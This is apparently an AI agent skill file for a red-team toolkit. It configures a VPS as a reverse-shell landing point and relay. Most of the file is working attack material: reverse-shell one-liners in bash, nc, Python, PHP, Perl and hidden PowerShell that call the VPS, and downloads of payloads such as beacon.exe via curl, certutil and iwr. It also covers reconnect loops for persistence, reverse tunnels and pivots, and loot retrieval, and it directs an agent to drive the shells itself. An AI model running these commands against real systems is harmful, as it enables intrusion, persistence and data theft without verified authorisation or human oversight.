---
name: vps-reverse-shell
description: Use a self-built VPS (<你的VPS_IP>, SSH private-key login) as a reverse-shell landing and relay point: 9000-9999 port listeners, driving non-interactive sessions, payload delivery, reverse tunnels
whenToUse: The target cannot connect back to this machine / a fixed public listener port is needed / a long-lived pivot is needed / the agent must deliver commands into a reverse shell by itself
role: exploit
enabled: true
---

# VPS relay and reverse shell (<你的VPS_IP>)

A self-built public VPS serving as the **reverse-shell landing point + payload delivery point + intranet relay pivot**. The target only needs internet access,
pop the shell to the VPS's 9000-9999 port; the agent delivers commands and reads back output **non-interactively** through tmux sessions.

## When to use / when not to

| Scenario | Choice |
| --- | --- |
| The target can connect directly to this machine (same segment, has a public IP) | Listen locally, **no need** for a VPS |
| The target can only egress and this machine is inside a NAT | ✅ Use the VPS; this is the main scenario |
| The target is a cloud host/container with restricted egress but can reach 80/443 | ✅ Use the VPS's 9000-9999 (if restricted, use a 443/80-like port, see troubleshooting) |
| You only need to run one command for the result | Prefer the HTTP channel of a web vulnerability/RCE; it is more stable and stealthier than a reverse shell |

## Assets and credentials

```
Host    : <你的VPS_IP> (Tencent Cloud, Ubuntu 24.04, 2C2G, hostname <VPS 主机名>)
User    : ubuntu (passwordless sudo)
Key     : ~/.dsh/redteam/toolkit/vps/id_rsa          ← mode 600; do not copy it into the repo or chat
Ports   : 9000-9999                                   ← the cloud security group only opened this range
Script  : ~/.dsh/redteam/toolkit/vps/vps.sh
```

**Key discipline**: the private key exists only at the path above. Never write key material into skill files, reports, repositories or conversations.

> **Placeholder convention**: `<你的VPS_IP>` = `<YOUR_VPS_IP>`, `<VPS 主机名>` = `<VPS hostname>`, `<目标上的密钥>` = `<key on the target>`, `<靶标>` = `<target name>`. These templates are left in Chinese on purpose as literal placeholders — substitute real values and do not retype them.

Ports already occupied long-term: **9001 / 9007 / 9009 (plus other temporary services such as 9008)**, and tmux sessions `cap / sh / up / www`.
**These are not part of this exercise — do not kill them and do not overwrite them.**

## Quick start

```bash
VPS=~/.dsh/redteam/toolkit/vps/vps.sh

$VPS status                 # see VPS status, free ports, existing sessions
$VPS listen                 # automatically pick a free port and start listening (or $VPS listen 9000)
# → once you have the port, use the vulnerability on the target to run the callback command (next section)
$VPS send 9000 'id; uname -a'      # after the target connects back, deliver commands
$VPS read 9000 60                  # read back the output
$VPS kill 9000                     # must clean up when done
```

`listen` uses tmux + rlwrap + an **auto re-listen loop**: it re-listens automatically after a disconnect, suitable for repeated triggering.

## Tool usage (vps.sh)

| Subcommand | Effect |
| --- | --- |
| `status` | VPS identity, system, tool readiness, 9000-9999 occupancy, tmux sessions |
| `port` | Automatically return a free port within 9000-9999 |
| `listen [port]` | Start a persistent listener (auto-selects if the port is omitted) and print a target-side command template |
| `sessions` | List tmux sessions on the VPS |
| `send <port> '<cmd>'` | **Deliver a command into an already-connected reverse shell** (the agent's main tool) |
| `read <port> [lines]` | Read back that session's recent output (default 200 lines) |
| `watch <port>` | Continuously refresh the output (for humans) |
| `attach <port>` | Take over the session with local tmux (for humans, exit with `Ctrl-B D`) |
| `kill <port>` | Close the listener + clean up the session + release the port |
| `serve [port] [dir]` | Start an HTTP service on the VPS so the target can download payloads (default 9008) |
| `push <local> [remote]` | Upload a file to the VPS |
| `get <remote> [local]` | Retrieve a file from the VPS (pull target artifacts back) |
| `sh '<command>'` | Run an arbitrary command on the VPS directly |

Environment variables can override: `VPS_HOST`, `VPS_KEY`.

## Target-side callback payloads (substitute the port you are listening on)

```bash
# Bash (most common)
bash -c 'bash -i >& /dev/tcp/<你的VPS_IP>/9000 0>&1'
bash -c 'exec bash -i &>/dev/tcp/<你的VPS_IP>/9000 <&1'

# nc family (versions with -e)
nc <你的VPS_IP> 9000 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <你的VPS_IP> 9000 > /tmp/f

# Python (fallback when nc is absent; compatible with python2/3)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<你的VPS_IP>",9000));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'

# PHP (common after a web-side getshell)
php -r '$s=fsockopen("<你的VPS_IP>",9000);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="<你的VPS_IP>";$p=9000;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Windows PowerShell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<你的VPS_IP>',9000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

**URL encoding**: when going through a web vulnerability (command injection/RCE), URL-encode the whole payload before passing it as a parameter, so that `&` and `>` are not truncated.

## Session upgrade and stabilization

A shell from a bare `nc` has no TTY: `sudo` and `su` do not work, and `vi`/`top` misbehave. Upgrade:

```bash
# Run on the target (python3 has the highest install rate)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null
```

```bash
# On this machine's side (after attaching), make Ctrl-C/arrow keys work
# Inside the reverse shell, in order: Ctrl-Z
stty raw -echo; fg
# Press Enter twice, then
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 160
```

**A more stable option: socat full-TTY listener** (socat is already installed on the VPS):

```bash
$VPS sh "tmux new-session -d -s rt-pty -t '' 'socat file:\`tty\`,raw,echo=0 tcp-listen:9000,reuseaddr'"
# Target side
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<你的VPS_IP>:9000
```

Auto-reconnect on disconnect (target-side loop):

```bash
while true; do bash -c 'bash -i >& /dev/tcp/<你的VPS_IP>/9000 0>&1'; sleep 10; done &
```

## Payload delivery (the VPS as a file relay)

```bash
$VPS serve 9100 ~/rt/payloads        # start an HTTP service on the VPS
$VPS push ./suo5 /home/ubuntu/rt/payloads/
# Target side (Linux)
curl -O http://<你的VPS_IP>:9100/suo5  or  wget http://<你的VPS_IP>:9100/suo5
# Target side (Windows)
certutil -urlcache -split -f http://<你的VPS_IP>:9100/beacon.exe C:\Windows\Temp\a.exe
powershell -c "iwr http://<你的VPS_IP>:9100/beacon.exe -OutFile C:\Windows\Temp\a.exe"
```

**Retrieving loot**: `$VPS get /home/ubuntu/rt/loot/dump.zip ~/.dsh/redteam/engagements/<靶标>/runs/`

## Reverse tunnels and relaying

When the target is inside an intranet and this machine cannot reach it, use the VPS as a pivot:

```bash
# Reverse tunnel: VPS:9200 → target intranet 10.0.0.5:8080 (run on the target)
ssh -R 9200:10.0.0.5:8080 -N -f -o StrictHostKeyChecking=no -i <目标上的密钥> ubuntu@<你的VPS_IP>
# Afterwards this machine reaches it via the VPS: ssh -L 8080:127.0.0.1:9200 ubuntu@<你的VPS_IP>

# socat port forwarding (on the VPS)
$VPS sh "tmux new-session -d -s fwd-9200 'socat TCP-LISTEN:9200,reuseaddr,fork TCP:10.0.0.5:8080'"
```

In WebShell scenarios combined with the skill `suo5-tunnel`: run the suo5 client on this machine and push the server to the target; a tunnel exit through the VPS is more stable.

## Discipline (must be observed)

1. **Port discipline**: only use 9000-9999; confirm a port is free with `$VPS port` or `$VPS status` before listening; **never occupy or kill 9001, 9007, 9009 or the `cap/sh/up/www` sessions**.
2. **Always `$VPS kill <port>` when done** — do not leave bare listeners around (they are both resource usage and traces).
3. **Credentials go into the database, not onto the VPS**: passwords/hashes captured on the target go into the local asset database with `redteam_credential_add` (plaintext `secret_value`), and artifacts into local `runs/`; **do not write credentials into the VPS home directory**.
4. **The VPS IP is visible to the target**: it is part of this exercise's infrastructure; do not leave additional personal information beyond it on the target.
5. **Persistence**: record every successfully obtained shell with `redteam_access_add` (host/account/method/privilege/session reference), every credential with `redteam_credential_add`, and archive attack scripts with `redteam_attack_file_add`.
6. **Every command sent with `send` must yield evidence retrievable from `read` output**; redirect important output to a file first and `get` it back, so the tmux scrollback buffer does not get flushed away.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| The target cannot connect back | First confirm the listener is really up: `$VPS sessions` + `$VPS sh "ss -ltnp \| grep <port>"`; then confirm the target can egress (on the target, `curl -s http://<你的VPS_IP>:<port>` returning a successful connection means the port is reachable) |
| Port outside the range / switching ports | The cloud security group only opened 9000-9999; anything outside the range will always fail |
| Repeated disconnects | Add a `while true` reconnect loop on the target side; or use the socat full-TTY approach |
| Output appears but commands do not run | The payload was truncated by the URL (`&`/`>`); URL-encode it as a whole |
| Garbled Chinese text | On the target run `export LANG=C.UTF-8`, or set the tmux option before `read`: `tmux set -t rt-<port> utf8 on` |
| No TTY, `sudo` errors | Upgrade the PTY (see above) |
| Local probing says "all ports connect" | The local gateway returns SYN-ACK on any port, so **local `nc -z` cannot determine VPS port reachability**; verify from an external node or from the target itself |

## Relationship to other skills

- `suo5-tunnel`: WebShell → SOCKS5 tunnel, whose exit can go through this VPS
- `webshell-toolkit`: Behinder/Godzilla/AntSword, managing a WebShell once obtained
- `cn-proxy-pool`: layer in a proxy when a domestic egress IP is needed (do not change local network configuration)
- `active-scan` / `fofa-recon`: continue mapping once the intranet is reachable
